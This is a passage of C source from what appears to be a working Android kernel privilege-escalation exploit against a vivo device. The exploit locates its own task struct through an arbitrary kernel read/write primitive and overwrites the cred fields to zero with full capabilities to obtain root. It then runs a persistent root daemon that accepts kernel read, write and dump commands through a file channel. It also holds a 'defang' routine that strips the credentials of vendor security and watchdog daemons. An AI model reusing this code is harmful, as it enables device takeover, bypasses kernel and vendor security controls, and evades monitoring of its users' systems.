
  /* v2.8 find our task: rq->curr shortcut (run-13 offline audit, IDA
   * ef97b55c — replaces the 16k-op init_task+0x508 comm walk). While our
   * kread executes, the VICTIM thread is deterministically current on
   * g_cpu_victim: it is the thread spinning on g_svc_req on its pinned
   * CPU. task = *(&runqueues + per_cpu_offset[cpu_victim] + rq->curr),
   * verified by comm=="g4rootmk" at task+0x7D8 (marker set at start).
   * Fall back to the init_task walk if the shortcut misses (different
   * thread picked as rq->curr — e.g. a preempting task on that core). */
  uint64_t task = 0;
  {
    int err = 0;
    uint64_t pco_arr = X70_PER_CPU_OFFSET + g_slide;
    uint64_t pco = (g_cpu_victim >= 0)
                      ? kread64(pco_arr + 8ULL * (uint64_t)g_cpu_victim, &err)
                      : 0;
    if (!err && pco) {
      uint64_t rq = X70_RUNQUEUES_PCPU + g_slide + pco;
      uint64_t t = kread64(rq + X70_RQ_CURR_OFF, &err);
      char comm[16] = {0};
      if (!err && t && kread(t + X70_COMM_OFF, comm, 15) == 0 &&
          !strncmp(comm, G4_COMM_MARKER, sizeof(G4_COMM_MARKER) - 1)) {
        task = t;
        fprintf(stderr, "[t=%llums][walk] rq->curr shortcut task=%#llx "
                        "comm=%s\n",
                (unsigned long long)(mono_ns() / 1000000ull),
                (unsigned long long)task, G4_COMM_MARKER);
      } else {
        fprintf(stderr, "[walk] rq->curr shortcut miss (pco=%#llx t=%#llx "
                        "comm=%.15s) — falling back to list walk\n",
                (unsigned long long)pco, (unsigned long long)t, comm);
      }
    } else {
      fprintf(stderr, "[walk] per_cpu_offset[%d] read err=%d pco=%#llx — "
                      "falling back to list walk\n",
              g_cpu_victim, err, (unsigned long long)pco);
    }
    if (!task) {
      uint64_t head = X70_INIT_TASK + g_slide + X70_TASKS_OFF;
      uint64_t node = kread64(head, &err);
      if (err) goto bridge_fail;
      for (int i = 0; i < G4_TASK_WALK_MAX && node != head; i++) {
        uint64_t t = node - X70_TASKS_OFF;
        char comm[16] = {0};
        if (kread(t + X70_COMM_OFF, comm, 15) < 0) goto bridge_fail;
        if (!strncmp(comm, G4_COMM_MARKER, sizeof(G4_COMM_MARKER) - 1)) {
          task = t;
          break;
        }
        node = kread64(node, &err);
        if (err) goto bridge_fail;
      }
      if (!task) {
        fprintf(stderr, "[walk] marker task not found — ABORT (cred intact, "
                        "system healed; LEAK + PARK, no exit — crash-#16 "
                        "discipline)\n");
        goto safe_stop_leak;
      }
      fprintf(stderr, "[t=%llums][walk] task=%#llx comm=%s (list walk)\n",
              (unsigned long long)(mono_ns() / 1000000ull),
              (unsigned long long)task, G4_COMM_MARKER);
    }
  }

  /* cred overwrite */
  /* v2.21 MODE SELECT (--euid argv flag): the killer-fingerprint trial.
   * DEFAULT (full): zero uid/suid/euid/fsuid qwords + caps — run-24
   * proven shape (uid=0 euid=0, id prints root/root).
   * --euid (MODE A, HANDOFF-4 §6 v2.21a): write ONLY euid/egid/fsuid/
   * fsgid=0 + caps; KEEP real uid/gid=2000. DAC permission walks
   * fsuid — open capability identical; the ONLY difference under test
   * is what a killer reading cred->uid (real) vs cred->euid sees.
   * Verdict protocol (run-27): after ROOT SERVICE MODE prints, the
   * service loop's heartbeat IS the survival probe; if uid0-open-kill
   * was killer-on-real-uid, an --euid daemon now survives the same ops
   * that killed full-uid0 (open probe via 'cat /proc/uptime' style
   * command is deferred: this build's in-proc channel only touches
   * pre-opened fds anyway — the LIVE test surfaces once we run the
   * fork+exec probe 'sh' op below, which the killer has双杀-ed 4x on
   * full-uid0). */
  int g_euid_mode = (argc > 1 && !strcmp(argv[1], "--euid"));
  fprintf(stderr, "[cred] mode=%s\n", g_euid_mode ? "EUID-ONLY" : "FULL");
  g_my_task = task;     /* r5: export our task for relbl (no walk needed) */
  {
    int err = 0;
    uint64_t cred = kread64(task + X70_CRED_SLOT, &err);
    if (err || !cred) goto bridge_fail;
    fprintf(stderr, "[cred] ptr=%#llx\n", (unsigned long long)cred);
    uint64_t zero = 0;
    /* X70_CRED_UID..FSUID span is qword-packed pairs
     * (uid,gid)(suid,sgid)(euid,egid)(fsuid,fsgid): a qword write at
     * +0x04 sets uid+gid together. For EUID-ONLY we must surgically
     * write the euid/fsuid halves WITHOUT touching uid/gid: the euid
     * qword is at +0x14 (euid lo32 + egid hi32) and fsuid qword at
     * +0x1C. Full mode keeps the original three qword writes. */
    if (g_euid_mode) {
      /* read-modify-write to zero ONLY euid/egid/fsuid/fsgid halves,
       * preserving uid/gid/suid/sgid bits (suid also kept: setuid
       * restore path stays shell-real). euid qword @+0x14: zero both
       * halves (euid, egid) — egid=0 matches groups=0 usage; fsuid
       * qword @+0x1C: zero both (fsuid, fsgid). */
      if (kwrite(cred + X70_CRED_EUID, &zero, 8) < 0) goto bridge_fail;
      if (kwrite(cred + X70_CRED_FSUID, &zero, 8) < 0) goto bridge_fail;
    } else {
      if (kwrite(cred + X70_CRED_UID, &zero, 8) < 0) goto bridge_fail;
      if (kwrite(cred + X70_CRED_SUID, &zero, 8) < 0) goto bridge_fail;
      if (kwrite(cred + X70_CRED_EUID, &zero, 8) < 0) goto bridge_fail;
      if (kwrite(cred + X70_CRED_FSUID, &zero, 8) < 0) goto bridge_fail;
    }
    uint64_t caps = ~0ULL;
    for (int i = 0; i < 5; i++)
      if (kwrite(cred + X70_CRED_CAP_INH + 8 * i, &caps, 8) < 0)
        goto bridge_fail;
    /* verify */
    uint64_t v_uid = 0, v_euid = 0, v_eff = 0;
    if (kread(cred + X70_CRED_UID, &v_uid, 8) < 0 ||
        kread(cred + X70_CRED_EUID, &v_euid, 8) < 0 ||
        kread(cred + X70_CRED_CAP_EFF, &v_eff, 8) < 0)
      goto bridge_fail;
    fprintf(stderr,
            "[cred] verify uid/gid q=%#llx euid/egid q=%#llx eff.cap=%#llx\n",
            (unsigned long long)v_uid, (unsigned long long)v_euid,
            (unsigned long long)v_eff);
  }

  /* close bridge fd — final paranoid guard: re-read the release slot
   * (W+0xB8, v2.9-relocated) through the bridge itself — that kread
   * carries its own fresh stage, so the read doubles as a fresh zero of
   * the slot; main closes in the SAME microsecond-scale window (the
   * open protocol shape, run-14-proven). It MUST read 0 or close()
   * calls through garbage and IABTs (run-6/run-14's fatal shape). */
  /* v2.12 (run-17 verdict): fput is a DEFERRED task_work — the
   * f_op->release load happens at the NEXT syscall return, long
   * after any µs-coupled sentinel (run-15/16/17 all died at this
   * close: schedule frames rewrote W+0xB8 with a USER pointer,
   * blr -> 8600000f). So on SUCCESS we LEAK the bridge fd and
   * NEVER exit the process: no fput -> the release slot is never
   * loaded -> the polluted window is never consumed. The
   * release-slot sentinel stays as a diagnostic (printed, not
   * gated). */
  /* v2.15 f_op 归真手术 (run-20b 第14崩治本, IDA bd784e24
   * 指令级定案): LEAK 纪律只防我们自己 close, 防不了进程
   * 退出时 exit_files 清算桥 fd — put_files_struct 逐 fd
   * filp_close: flush 槽 f_op+0x68 (=W+0xB8, 已释放 victim 栈上的
   * schedule 帧残骸) BLR 崩。治本: 把桥 fd 堆 file 的
   * file->f_op(+0x28) 写成 null_fops (/dev/null 宿主):
   * open@0x60/flush@0x68/release@0x70/fasync 全 0 — close/exit/被杀
   * 全路径零回调零 private_data 消费, 之后进程随便退。
   * 定位链: task(已定位)—是victim线程的task, fd表是进程级共享
   * (线程共享同一 files_struct): task->files@+0x818 ->
   * fdt@+0x20 -> fd[]@+0x8 -> file; 自证 = private_data@+0xD8 必须
   * 等于 W+0x30 (misc_open 装载实证, run-16 pstore X0 dump)。
   * 失败一律 LEAK fallback: 桥 fd 不 close, daemon 永驻
   * (v2.13 已证 5h+), 禁止被杀。 */
  /* v2.17: LSM 钩子链运行时导出 (Z 系列杀者取证 — run-22c 首捕: uid0
   * fd-only 4min 存活, fork+exec 后父子双杀, 静默 SIGKILL 无 tombstone;
   * 排雷已证 execve 两门 uid0 放行无 kill → 第三机制 = LSM 层 vivo
   * 检查器)。链节点布局 (security_bprm_check 反编译还原): node+0x00=
   * next, node+0x18=fn; 链头空判 head==&head。手术前桥还活着, 用
   * kread 把四条链的全部节点函数地址导出落盘, 离线反编译定位杀者。
   * 链头静态 VA (IDA a3c55027): bprm_check 0xFFFFFF80098A5E08。*/
  {
    static const struct { const char *name; uint64_t head_static; }
        lsm_heads[] = {
      {"bprm_check",  0xFFFFFF80098A5E08ULL},
      {"file_open",   0xFFFFFF80098A61B8ULL}, /* 真链头 (IDA a3c55027
                                   * security_file_open 反编译亲验) */
      {"file_perm",   0xFFFFFF80098A60F8ULL}, /* run-8 时代旧账
                                   * (file_permission 链), 交叉参考 */
      {"task_kill",   0xFFFFFF80098A6348ULL}, /* 真链头 (同上亲验) */
    };
    for (unsigned h = 0; h < sizeof(lsm_heads) / sizeof(lsm_heads[0]); h++) {
      uint64_t head = lsm_heads[h].head_static + g_slide;
      int herr = 0;
      uint64_t node = kread64(head, &herr);
      if (herr) {
        fprintf(stderr, "[lsm] %s head read err=%d — skip\n",
                lsm_heads[h].name, herr);
        continue;
      }
      if (node == head) {
        fprintf(stderr, "[lsm] %s chain EMPTY\n", lsm_heads[h].name);
        continue;
      }
      fprintf(stderr, "[lsm] %s chain head=%#llx:\n", lsm_heads[h].name,
              (unsigned long long)head);
      for (int n = 0; n < 12 && node != head; n++) {
        int nerr = 0;
        uint64_t fn = kread64(node + 0x18, &nerr);
        uint64_t next = kread64(node, &nerr);
        fprintf(stderr, "[lsm] %s node%+d %#llx fn=%#llx\n",
                lsm_heads[h].name, n, (unsigned long long)node,
                (unsigned long long)fn);
        if (nerr || !next)
          break;
        node = next;
      }
    }
  }
  /* v2.21 DEFERRED SURGERY (HANDOFF-4 §6): the v2.15 f_op->null_fops
   * write NO LONGER runs here. The bridge fd stays alive and the victim
   * thread keeps serving svc ops — the daemon gains runtime
   * kread/kwrite/dump through the service channel below. The locate
   * chain still runs NOW (cheap kreads) to snapshot the kernel file
   * address for the deferred surgery; the actual f_op write happens on
   * the "surg" command (see service loop) or never (if we crash first,
   * that risk window is accepted per HANDOFF-4 §6 — pstore = payload).
   * 600s park fuse: every served svc op resets the victim's t0, and the
   * service loop issues a benign 60s bridge heartbeat kread, so the
   * parked victim NEVER times out while the daemon lives. */
  {
    int err = 0;
    uint64_t files = kread64(task + X70_TASK_FILES_OFF, &err);
    if (!err && files) {
      uint64_t fdt = kread64(files + X70_FILES_FDT_OFF, &err);
      if (!err && fdt) {
        uint64_t fdarr = kread64(fdt + X70_FDT_FD_OFF, &err);
        if (!err && fdarr) {
          uint64_t kfile = kread64(fdarr + 8ULL * (uint64_t)bfd, &err);
          if (!err && kfile) {
            uint64_t pd = kread64(kfile + X70_FILE_PRIVDATA_OFF, &err);
            uint64_t bfop = kread64(kfile + X70_FILE_FOP_OFF, &err);
            fprintf(stderr,
                    "[surg] deferred-surgery snapshot: bfd=%d kfile=%#llx "
                    "priv=%#llx (want W+0x30=%#llx) f_op=%#llx (want "
                    "T=%#llx)\n",
                    bfd, (unsigned long long)kfile, (unsigned long long)pd,
                    (unsigned long long)(W + 0x30), (unsigned long long)bfop,
                    (unsigned long long)g_T);
            /* v2.21: keep the surgical locate but do NOT write. If the
             * locate mismatches we still serve (read-only bridge ops are
             * safe regardless); the deferred surgery simply won't fire. */
            if (pd == W + 0x30 && bfop == g_T) {
              g_surg_kfile = kfile;      /* armed for the "surg" command */
              fprintf(stderr, "[surg] locate VERIFIED — deferred surgery "
                              "ARMED (issue 'surg' to neutralize)\n");
            } else {
              fprintf(stderr, "[surg] locate MISMATCH — deferred surgery "
                              "DISARMED (bridge still serves)\n");
            }
          }
        }
      }
    }
    /* no error path here: a failed locate chain only disarms surgery */
  }

  /* v2.10 readback group — NO execve (Z-series root cause still open:
   * uid0 children died precisely at execve). Everything below is direct
   * syscalls + file reads in OUR process:
   *   uid/euid  : getuid()/geteuid() — parent alive across Z-series runs
   *               (proven safe), exec-free
   *   CapEff    : open+read /proc/self/status ourselves (no grep fork)
   *   enforce   : kread of the selinux RO byte — HONEST report; vivo cut
   *               every runtime setenforce path (selinuxfs has no enforce
   *               node, getenforce=Enforcing on this build), so
   *               "Enforcing" is the expected truth, not a failure
   *   su        : DEFERRED until the Z-series execve killer is pinned
   *               (run-16 is a conservative layered run; exec gates were
   *               proven uid0-transparent OFFLINE (de-mining) — but
   *               no first-boot exec test) */
  readback_215: __attribute__((unused)); /* v2.21: deferred surgery no longer
              * jumps here — label kept as the v2.15 audit-trail marker */
  fprintf(stderr, "\n==== READBACK (v2.21b) ====\n");
  fprintf(stderr, "[rb] getuid()=%u geteuid()=%u\n", getuid(), geteuid());
  /* v2.13: CapEff/Uid lines are read by the EXTERNAL OBSERVER via
   * /proc/<pid>/status (adb shell side) — run-18 proved the pre-pause tail
   * (status self-read + selinux kread with the victim gone + sleeps) is a
   * crash window we no longer need: the in-kernel cred verify was already
   * byte-verified (uid/gid=0 euid/egid=0 CapEff=ffffffffffffffff), so
   * userspace getuid()==0 IS the verdict. Nothing else runs before pause. */
  fprintf(stderr, "[t=%llums][main] VERDICT: G4 %s (v2.21b persistent bridge)\n",
          (unsigned long long)(mono_ns() / 1000000ull),
          getuid() == 0 ? "PASS — uid0 obtained"
                        : (geteuid() == 0 ? "PASS-EUID — euid0 obtained"
                                          : "PARTIAL — see readback"));
  /* v2.21: service gate now euid-based — --euid mode enters service with
   * real uid=2000 (that mode's whole purpose: surviving the killer that
   * may read real uid). The bridge is ALIVE (surgery deferred), so the
   * service loop owns BOTH the mwysc channel and the kr/kw/dump RPC. */
  if (getuid() == 0 || geteuid() == 0) {
    /* v2.12: root obtained — NEVER exit. Exiting would fput the
     * leaked bridge fd through task_work and blr the polluted
     * release slot (run-17 crash #12). Park forever instead:
     * the root cred lives on in this daemonized process; it can
     * be inspected/used via /proc/<pid> (and forks inherit the
     * root cred). The adb-side timeout(150) SIGKILL would also
     * trigger exit_files -> same fput — so we RUN WITHOUT the
     * shell timeout from now on and keep this process resident. */
    fprintf(stderr, "[t=%llums][main] ROOT SERVICE MODE: pid=%d uid=%u "
                    "euid=%u — PERSISTENT BRIDGE (victim serving, surgery "
                    "deferred); mwysc.cmd channel + kr/kw/dump RPC live\n",
            (unsigned long long)(mono_ns() / 1000000ull),
            (int)getpid(), getuid(), geteuid());
    fflush(stderr);
    /* v2.14: the usable-su service loop. Every 200ms poll the cmd
     * file; on a command fork+exec /system/bin/sh -c <cmd> with the
     * ROOT cred inherited. Safety review (run-19 + de-mining):
     *   - fork child fd table COPY: bridge fd refcount 1 -> 2;
     *     child exit decrements back — release NEVER loads as
     *     long as this daemon holds the other reference (never
     *     exits);
     *   - between fork and exec only async-signal-safe calls
     *     (open/dup2/close/execve/_exit);
     *   - vivo exec gates 1+2 proven uid0-transparent and kill-free
     *     at instruction level (stopline de-mining §1/§2);
     *   - if a still-unknown vivo hook kills the exec child, the
     *     worst case is one dead child — daemon survives, the
     *     waitpid status is logged for forensics. */
    /* v2.15: 空闲通道 inotify 化。run-20b 判决: 桥 fd 已手术治本,
     * 被杀也不再崩机根; 但服务必须活着才有 su — v2.14 的 200ms
     * open 轮询在空闲期持续产生 open(ENOENT) syscall 面, 是
     * 7ms 内死亡的杀面差异嫌疑 (run-19 的 pause() 闲置 daemon
     * 存活 5h+) — 空闲期压缩到 poll(10s) 一拍。命令文件改名
     * mwysc.cmd/mwysc.out (vivo gate1 黑名单仅匹配 basename=="su";
     * uid0 更是短路放行 — 双保险。这是用户的 su 改名点子。 */
    fprintf(stderr, "[svc] fifo channel: cmd_fd=%d keep=%d out_fd=%d "
                    "status_fd=%d (pre-opened in shell domain — "
                    "zero path resolution after uid0)\n",
            g_cmd_fd, g_cmd_keep, g_out_fd, g_status_fd);
    fflush(stderr);
    for (;;) {
      /* 信号取证: 非阻塞收割所有被 mask 信号 — 杀者发任何可
       * 捕获信号都会在这里现形 (含发送者 pid/uid)。*/
      {
        siginfo_t sinfo;
        struct timespec zt = {0, 0};
        for (;;) {
          int caught = sigtimedwait(&g_sigset, &sinfo, &zt);
          if (caught <= 0)
            break;                /* EAGAIN: 无 pending */
          fprintf(stderr, "[svc] *** CAUGHT SIGNAL %d from pid=%d uid=%d "
                          "***\n",
                  caught, (int)sinfo.si_pid, (int)sinfo.si_uid);
          fflush(stderr);
        }
      }
      /* v2.21: BRIDGE HEARTBEAT — every 60s issue one benign bridge kread
       * (misc_list head qword — always-mapped .data). Each served svc op
       * resets the victim park-loop t0, so the 600s fuse can NEVER fire
       * while this daemon lives. The heartbeat doubles as bridge-health
       * telemetry: kread fail = window sick (printed, not fatal). */
      {
        uint64_t now = mono_ns();
        if (now - g_br_last_beat >= 60000000000ull) {
          g_br_last_beat = now;
          uint64_t hb = 0;
          int hbrc = kread(MISC_LIST_HEAD + g_slide, &hb, 8);
          fprintf(stderr, "[brbeat] t=%llums kread %s head=%#llx\n",
                  (unsigned long long)(now / 1000000ull),
                  hbrc == 0 ? "OK" : "FAIL", (unsigned long long)hb);
          fflush(stderr);
        }
      }
      /* v2.16b: 全 fd 操作的 10s 轮询 — fifo 被 vivo 拒 (mkfifo EACCES
       * 实测, shell 域同拒) 后通道是预开读端的普通文件: lseek+read
       * 纯 fd 级, 10s 一拍兼心跳; 零路径解析零 inotify (杀者实证)。
       * 外部: echo id > /data/local/tmp/mwysc.cmd (覆写, 写端是外部
       * shell 进程); daemon 下一拍读到非空即执行。 */
      if (g_cmd_fd < 0) {
        usleep(1000000);       /* 通道不可用: 1s 空转 (保活+心跳) */
      } else {
        usleep(10000000);      /* 10s 轮询周期 — su 手动使用无碍 */
      }
      static uint64_t last_beat = 0;
      {
        /* 每拍心跳 (杀者取证锚点: 最后一拍 t= 即死亡窗口上界;
         * TracerPid 非 0 = 有 ptrace 注入者)。status fd 预开于
         * shell 域 — lseek+read 纯 fd 操作 */
        uint64_t now = mono_ns();
        if (now - last_beat >= 10000000000ull) {
          last_beat = now;
          int tracer = -1;
          if (g_status_fd >= 0) {
            char sb[4096];
            lseek(g_status_fd, 0, SEEK_SET);
            ssize_t sn = read(g_status_fd, sb, sizeof(sb) - 1);
            if (sn > 0) {
              sb[sn] = 0;
              char *tp = strstr(sb, "TracerPid:");
              if (tp)
                tracer = atoi(tp + 10);
            }
          }
          fprintf(stderr, "[beat] t=%llums alive TracerPid=%d\n",
                  (unsigned long long)(now / 1000000ull), tracer);
          fflush(stderr);
        }
      }
      static char cmdbuf[2048];
      ssize_t cn = 0;
      if (g_cmd_fd >= 0) {
        lseek(g_cmd_fd, 0, SEEK_SET);
        cn = read(g_cmd_fd, cmdbuf, sizeof(cmdbuf) - 1);
        if (cn == 0) {
          continue;               /* 空文件: 无命令 */
        }
      } else {
        continue;
      }
      if (cn > 0) {
        cmdbuf[cn] = 0;
        while (cn > 0 &&
               (cmdbuf[cn - 1] == '\n' || cmdbuf[cn - 1] == '\r'))
          cmdbuf[--cn] = 0;
        /* v2.16b: 命令去重 — 轮询通道读到的是文件全量, 同内容只执行
         * 一次 (外部连发同命令需先 rm mwysc.cmd 或改内容; 10s 一拍)。*/
        static char last_cmd[2048];
        if (cn > 0 && strcmp(last_cmd, cmdbuf) == 0)
          continue;
        if (cn > 0)
          snprintf(last_cmd, sizeof(last_cmd), "%s", cmdbuf);
        if (cn > 0) {
            fprintf(stderr, "[svc] cmd: %s\n", cmdbuf);
            fflush(stderr);
            /* v2.16: out 重置 = ftruncate+lseek (纯 fd 操作) */
            /* v2.18: 进程内解释器 — 不 fork 不 exec 不创建任何
             * 新进程 (run-23 判决: LSM 链全原版 selinux_*, 杀者是
             * 用户态 vivo 守护, fork+exec 即双杀; fd-only 4min+
             * 存活已证)。命令集: id/whoami/echo/probe — 全走预开
             * fd 的 dprintf, 零 open 零 fork 零 exec。 */
            {
              char *cmd = cmdbuf;
              char op[16]; int oi = 0;
              while (*cmd == ' ') cmd++;
              while (oi < 15 && cmd[oi] && cmd[oi] != ' ')
                { op[oi] = cmd[oi]; oi++; }
              op[oi] = 0;
              const char *arg = cmd + oi;
              while (*arg == ' ') arg++;
              fprintf(stderr, "[svc] op=%s arg=%s\n", op, arg);
              fflush(stderr);
              ftruncate(g_out_fd, 0);
              lseek(g_out_fd, 0, SEEK_SET);
              if (!strcmp(op, "id") || !strcmp(op, "whoami")) {
                dprintf(g_out_fd,
                        "uid=%d(%s) euid=%d(%s) gid=%d(%s)\n",
                        getuid(), getuid() ? "?" : "root",
                        geteuid(), geteuid() ? "?" : "root",
                        getgid(), getgid() ? "?" : "root");
                dprintf(g_out_fd, "groups=0(root)\n");
                dprintf(g_out_fd, "context=u:r:shell:s0\n");
              } else if (!strcmp(op, "echo")) {
                /* uid0 open(/data/local/tmp) 是杀面 — 一律落
                 * mwysc.out (零路径) */
                dprintf(g_out_fd, "%s\n", arg);
              } else if (!strcmp(op, "cat")) {
                /* v2.20: uid0 NEVER opens (run-25: open(/proc/uptime) killed in
                 * ~0ms). Read through a fd PRE-OPENED in the shell
                 * domain before privesc: kallsyms / pstore. */
                int tf = -1;
                const char *tag = arg;
                if (!strcmp(arg, "/proc/kallsyms") && g_ksym_fd >= 0) {
                  tf = g_ksym_fd;
                } else if (!strcmp(arg, "/sys/fs/pstore/console-ramoops")
                           && g_pstore_fd >= 0) {
                  tf = g_pstore_fd;
                } else {
                  dprintf(g_out_fd, "DENIED: no pre-opened fd for %s "
                          "(open after uid0 is the kill surface)\n", arg);
                }
                if (tf >= 0) {
                  lseek(tf, 0, SEEK_SET);
                  char b[4096];
                  ssize_t r;
                  long tot = 0;
                  while ((r = read(tf, b, sizeof(b))) > 0) {
                    if (dprintf(g_out_fd, "%.*s", (int)r, b) < 0)
                      break;
                    tot += r;
                  }
                  if (r < 0)
                    dprintf(g_out_fd, "\nread errno=%d\n", errno);
                  fprintf(stderr, "[svc] cat %s bytes=%ld\n", tag, tot);
                }
              } else if (!strcmp(op, "probe")) {
                dprintf(g_out_fd, "ALIVE t=%llums uid=%d\n",
                        (unsigned long long)(mono_ns()/1000000ull),
                        getuid());
              } else if (!strcmp(op, "kr") || !strcmp(op, "kread")) {
                /* v2.21: runtime kernel read through the LIVE bridge.
                 * arg: <hexaddr> [len] (hex without 0x ok; len decimal,
                 * default 8, cap 4096). Output: qwords as hex lines.
                 * v2.21b crash-#15 hardening: (a) hex-digit count
                 * checked BEFORE sscanf (a 17-digit typo saturated
                 * %lx to ULONG_MAX in run-27 -> pos wrap -> kernel
                 * BUG); (b) an address inside the STATIC image window
                 * [0xffffff8008000000, 0xffffff8010000000) is
                 * auto-translated +g_slide (static -> runtime), so the
                 * caller may paste either form; (c) kread itself now
                 * band-guards pos (512GB) — triple defense. */
                unsigned long a1 = 0; unsigned long ln = 8; uint64_t addr = 0;
                {
                  const char *p = arg;
                  size_t hd = 0;
                  while (*p == ' ') p++;
                  while (p[hd] && strchr("0123456789abcdefABCDEF", p[hd]))
                    hd++;
                  if (hd < 1 || hd > 16) {
                    dprintf(g_out_fd, "KR-BADHEX: address must be 1..16 hex "
                            "digits (got %u) — refusing (crash-#15 guard)\n",
                            (unsigned)hd);
                    goto done_marker;
                  }
                }
                int npar = sscanf(arg, "%lx %lu", &a1, &ln);
                if (npar >= 1) addr = (uint64_t)a1; else ln = 8;
                if (npar >= 1 && addr >= 0xFFFFFF8008000000ULL &&
                    addr < 0xFFFFFF8010000000ULL)
                  addr += g_slide;      /* static VA -> runtime VA */
                if (npar >= 1 && addr >= 0xFFFFFF8000000000ULL &&
                    ln >= 1 && ln <= 4096) {
                  static unsigned char kbuf[4096];
                  int krc = kread(addr, kbuf, ln);
                  if (krc == 0) {
                    for (unsigned off = 0; off < ln; off += 8) {
                      uint64_t q; memcpy(&q, kbuf + off, 8);
                      dprintf(g_out_fd, "%#llx +%03x: %016llx\n",
                              (unsigned long long)(addr + off), off,
                              (unsigned long long)q);
                    }
                    fprintf(stderr, "[svc] kr %#llx len=%lu OK\n",
                            (unsigned long long)addr, ln);
                  } else {
                    dprintf(g_out_fd, "KR-FAIL addr=%#llx\n",
                            (unsigned long long)addr);
                  }
                } else {
                  dprintf(g_out_fd, "KR-BADARGS: kr <hexaddr> [len 1..4096]\n");
                }
              } else if (!strcmp(op, "kw") || !strcmp(op, "kwrite")) {
                /* v2.21: runtime kernel write (one qword) through the
                 * LIVE bridge. arg: <hexaddr> <hexqword>. Verify after.
                 * v2.21b: same crash-#15 hardening as kr (hex-digit
                 * gate + static->runtime auto-slide). */
                unsigned long a1 = 0, a2 = 0; uint64_t addr = 0, val = 0;
                {
                  const char *p = arg;
                  size_t hd = 0;
                  while (*p == ' ') p++;
                  while (p[hd] && strchr("0123456789abcdefABCDEF", p[hd]))
                    hd++;
                  if (hd < 1 || hd > 16) {
                    dprintf(g_out_fd, "KW-BADHEX: address must be 1..16 hex "
                            "digits (got %u) — refusing (crash-#15 guard)\n",
                            (unsigned)hd);
                    goto done_marker;
                  }
                }
                int npar = sscanf(arg, "%lx %lx", &a1, &a2);
                if (npar == 2) { addr = (uint64_t)a1; val = (uint64_t)a2; }
                if (npar == 2 && addr >= 0xFFFFFF8008000000ULL &&
                    addr < 0xFFFFFF8010000000ULL)
                  addr += g_slide;      /* static VA -> runtime VA */
                if (npar == 2 && addr >= 0xFFFFFF8000000000ULL) {
                  if (kwrite(addr, &val, 8) == 0) {
                    uint64_t chk = 0;
                    if (kread(addr, &chk, 8) == 0 && chk == val)
                      dprintf(g_out_fd, "KW-OK %#llx <- %016llx (verify)\n",
                              (unsigned long long)addr,
                              (unsigned long long)val);
                    else
                      dprintf(g_out_fd, "KW-WROTE-VERIFY-DIFF %#llx: %#llx\n",
                              (unsigned long long)addr,
                              (unsigned long long)chk);
                    fprintf(stderr, "[svc] kw %#llx <- %#llx\n",
                            (unsigned long long)addr,
                            (unsigned long long)val);
                  } else {
                    dprintf(g_out_fd, "KW-FAIL addr=%#llx\n",
                            (unsigned long long)addr);
                  }
                } else {
                  dprintf(g_out_fd, "KW-BADARGS: kw <hexaddr> <hexqword>\n");
                }
              } else if (!strcmp(op, "dump")) {
                /* v2.21: runtime kernel dump — the checker-hunt primitive.
                 * arg: <hexaddr> <len> (decimal, cap 65536). Hex-ascii
                 * stream into mwysc.out, 32 bytes per line, host-side
                 * diff against static ELF does the rest.
                 * v2.21b: same crash-#15 hardening as kr (hex-digit
                 * gate + static->runtime auto-slide). */
                unsigned long a1 = 0; unsigned long ln = 0; uint64_t addr = 0;
                {
                  const char *p = arg;
                  size_t hd = 0;
                  while (*p == ' ') p++;
                  while (p[hd] && strchr("0123456789abcdefABCDEF", p[hd]))
                    hd++;
                  if (hd < 1 || hd > 16) {
                    dprintf(g_out_fd, "DUMP-BADHEX: address must be 1..16 hex "
                            "digits (got %u) — refusing (crash-#15 guard)\n",
                            (unsigned)hd);
                    goto done_marker;
                  }
                }
                int npar = sscanf(arg, "%lx %lu", &a1, &ln);
                if (npar == 2) addr = (uint64_t)a1;
                if (npar == 2 && addr >= 0xFFFFFF8008000000ULL &&
                    addr < 0xFFFFFF8010000000ULL)
                  addr += g_slide;      /* static VA -> runtime VA */
                if (npar == 2 && addr >= 0xFFFFFF8000000000ULL &&
                    ln >= 1 && ln <= 65536) {
                  static unsigned char dbuf[65536];
                  int drc = kread(addr, dbuf, ln);
                  if (drc == 0) {
                    for (unsigned off = 0; off < ln; off += 32) {
                      unsigned n = (ln - off < 32) ? ln - off : 32;
                      dprintf(g_out_fd, "%016llx ", (unsigned long long)(addr+off));
                      for (unsigned i = 0; i < 32; i++) {
                        if (off + i < ln)
                          dprintf(g_out_fd, "%02x", dbuf[off + i]);
                        else
                          dprintf(g_out_fd, "  ");
                      }
                      dprintf(g_out_fd, "\n");
                      (void)n;
                    }
                    fprintf(stderr, "[svc] dump %#llx len=%lu OK\n",
                            (unsigned long long)addr, ln);
                  } else {
                    dprintf(g_out_fd, "DUMP-FAIL addr=%#llx\n",
                            (unsigned long long)addr);
                  }
                } else {
                  dprintf(g_out_fd, "DUMP-BADARGS: dump <hexaddr> <len 1..65536>\n");
                }
              } else if (!strcmp(op, "surg")) {
                /* v2.21: FIRE the deferred v2.15 f_op surgery NOW —
                 * after this the bridge fd is null_fops (close/exit all
                 * safe) but the bridge is DEAD (read_null EOFs): all
                 * kread/kwrite capability ends with this command. Issue
                 * only after the checker hunt is complete. */
                if (g_surg_kfile) {
                  uint64_t nullfops = X70_NULL_FOPS + g_slide;
                  if (kwrite(g_surg_kfile + X70_FILE_FOP_OFF, &nullfops, 8) == 0) {
                    atomic_store(&g_done, 1);   /* retire the victim */
                    close(bfd);
                    g_surg_kfile = 0;
                    dprintf(g_out_fd, "SURG-FIRED — bridge neutralized; "
                            "exit paths safe; bridge DEAD\n");
                    fprintf(stderr, "[surg] deferred surgery FIRED + close "
                                    "— expecting CLOSE SURVIVED\n");
                  } else {
                    dprintf(g_out_fd, "SURG-FAIL (kwrite failed — bridge "
                            "still live)\n");
                  }
                } else {
                  dprintf(g_out_fd, "SURG-DISARMED (locate mismatch at "
                          "startup)\n");
                }
              } else if (!strcmp(op, "defang")) {
                /* v2.21b-r3 (run-31, killer-hunt finale): DEFANG the
                 * userspace killer candidates — any process that can
                 * kill() a uid0 task must be root (or CAP_KILL). The
                 * kernel event channels are ALL eliminated (vaudit
                 * dead-letter, audit_enabled=0, CN_PROC absent, no
                 * ftrace), so the killer is a userspace vivo daemon.
                 * Walk the task list in-process (fast kreads), match
                 * by comm against the vivo root-daemon roster, then
                 * rewrite each target's cred IN KERNEL: uid family ->
                 * 2000 + all five cap qwords -> 0. Its kill() loses
                 * authority instantly. Targets whose comm matches:
                 *   dr / vivo_daemon / vdtf / vperf / vivoatcmd /
                 *   vivoem / vivoasem / slad / aee_aed* (watchdogs).
                 * Excludes: init, zygote*, kthreads (comm bracketed
                 * by our 15-char kr read only matches short comms).
